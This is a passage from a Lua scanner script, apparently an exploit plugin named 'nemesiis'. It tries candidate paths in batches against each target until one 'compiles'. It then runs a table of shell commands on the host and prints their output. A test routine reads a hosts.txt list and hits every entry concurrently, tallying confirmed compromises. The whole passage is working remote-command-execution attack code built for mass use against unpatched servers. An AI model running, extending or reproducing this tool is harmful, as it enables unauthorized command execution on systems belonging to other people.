    -- few enough connects that the device and the scheduler keep up.
    while i <= #names and not stop do
        local tasks, spawned = {}, 0

        while spawned < BATCH and i <= #names do
            local name = names[i]
            local target_rel = build_target_rel(name)
            i = i + 1
            spawned = spawned + 1
            tried = tried + 1
            local task, serr = tcp.spawn(coroutine.create(function()
                return runner(ctx, target_rel, spawn_body, read_body, probe_cmdline)
            end))
            if task then
                tasks[#tasks + 1] = { task = task, name = name, target_rel = target_rel }
            else
                log_error("nemesiis: %s: spawn failed (%s)", name, tostring(serr))
            end
        end

        local results
        if #tasks > 0 then
            local handles = {}
            for k = 1, #tasks do
                handles[k] = tasks[k].task
            end
            results = tcp.gather(handles)
        end

        local errored = 0
        for k = 1, #tasks do
            local name = tasks[k].name
            local r = (results and results[k]) or { ok = false, error = "no result" }

            if not r.ok then
                -- the coroutine itself blew up: internal, not the network
                log_error("nemesiis: %s: %s", name, tostring(r.error))
            else
                local v = r.values or {}
                if v[1] == true then
                    found_rel, out, errout = tasks[k].target_rel, v[2] or "", v[3] or ""
                    log_debug("nemesiis: %s: compiled, path pinned", name)
                    stop = true
                    break
                end

                local kind, status, body = v[2], v[3] or "", v[4] or ""
                if kind == "transport" then
                    -- says nothing about the path, so it is only summarised per wave
                    errored = errored + 1
                    last_status = tostring(status)
                else
                    last_status, last_body = status, body
                    log_debug("nemesiis: %s: %s=%s", name, tostring(kind), status)
                    if kind == "read" then
                        viable = viable + 1
                    end
                    rejects = status:find(" 400 ", 1, true) and (rejects + 1) or 0
                    forbidden = status:find(" 403 ", 1, true) and (forbidden + 1) or 0
                    if rejects >= 2 then
                        -- the patched build rejects the URL shape itself, whatever
                        -- the directory name; two in a row, a lone 400 is noise
                        log_debug("nemesiis: stopped: 400 on two candidates in a row")
                        stop = true
                        break
                    end
                    if forbidden >= 3 then
                        -- a filter or access policy refuses the shape, not the name
                        log_debug("nemesiis: stopped: 403 on three candidates in a row")
                        stop = true
                        break
                    end
                end
            end
        end

        if not stop and errored > 0 then
            log_debug("nemesiis: %d of %d requests failed in transport", errored, spawned)
            dead = (errored == spawned) and (dead + 1) or 0
            if dead >= 2 then
                log_debug("nemesiis: stopped: two waves in a row failed entirely, the transport is not working")
                stop = true
            end
        elseif not stop then
            dead = 0
        end
    end

    if not found_rel then
        report_failure(last_status, tried, viable, last_body)
        return ("NEMESIIS %s:%d :: not confirmed"):format(ip, port)
    end

    -- The path is pinned: print the probe result, then run the rest of the
    -- table against the same page.
    log_sui("$ %s\n%s", COMMANDS[1],
        out ~= "" and out or (READ and "(no output)" or "(spawn only)"))
    if errout ~= "" then
        log_sui("stderr:\n%s", errout)
    end

    local extra = (#COMMANDS > 1) and run_commands(ctx, found_rel, 2) or 0

    return ("NEMESIIS %s:%d :: %d/%d commands ok :: %s")
        :format(ip, port, extra + 1, #COMMANDS,
            out ~= "" and out or (READ and "(no output)" or "(spawn only)"))
end

function Test()
    local path = "hosts.txt"
    local default_port = 80

    if not io or not io.open then
        log_error("nemesiis: io library unavailable, cannot read %s", path)
        return
    end

    local fh, ferr = io.open(path, "r")
    if not fh then
        log_error("nemesiis: cannot read %s: %s", path, tostring(ferr))
        return
    end

    local targets, seen = {}, {}
    for line in fh:lines() do
        local entry = line:gsub("^%s+", ""):gsub("%s+$", "")
        if entry ~= "" and entry:sub(1, 1) ~= "#" then
            local ip, port = entry:match("^([^:]+):(%d+)$")
            if ip then
                port = tonumber(port)
            else
                ip, port = entry, default_port
            end

            if ip and port and port > 0 and port <= 65535 then
                local key = ip .. ":" .. tostring(port)
                if not seen[key] then
                    seen[key] = true
                    targets[#targets + 1] = { ip = ip, port = port }
                end
            else
                log_error("nemesiis: %s: unparsable line %q", path, entry)
            end
        end
    end
    fh:close()

    if #targets == 0 then
        log_error("nemesiis: %s holds no targets", path)
        return
    end

    log_info("nemesiis: %d target(s) from %s", #targets, path)

    local tasks = {}
    for i = 1, #targets do
        local target = targets[i]
        local task, serr = tcp.spawn(coroutine.create(function()
            return action(target)
        end))
        if task then
            tasks[#tasks + 1] = { task = task, target = target }
        else
            log_error("nemesiis: %s:%d: spawn failed (%s)", target.ip, target.port, tostring(serr))
        end
    end

    if #tasks == 0 then
        return
    end

    local handles = {}
    for i = 1, #tasks do
        handles[i] = tasks[i].task
    end
    local results = tcp.gather(handles)

    local confirmed = 0
    for i = 1, #tasks do
        local target = tasks[i].target
        local r = results and results[i]

        if r and r.ok then
            local line = (r.values and r.values[1]) or "done"
            if tostring(line):find("not confirmed", 1, true) then
                log_debug("nemesiis: %s:%d: %s", target.ip, target.port, tostring(line))
            else
                confirmed = confirmed + 1
                log_info("nemesiis: %s:%d: %s", target.ip, target.port, tostring(line))
            end
        else
            log_error("nemesiis: %s:%d: %s", target.ip, target.port,
                tostring((r and r.error) or "no result"))
        end
    end

    return ("NEMESIIS hosts.txt :: %d/%d confirmed"):format(confirmed, #tasks)
end

return { portrule = portrule, action = action, test = Test }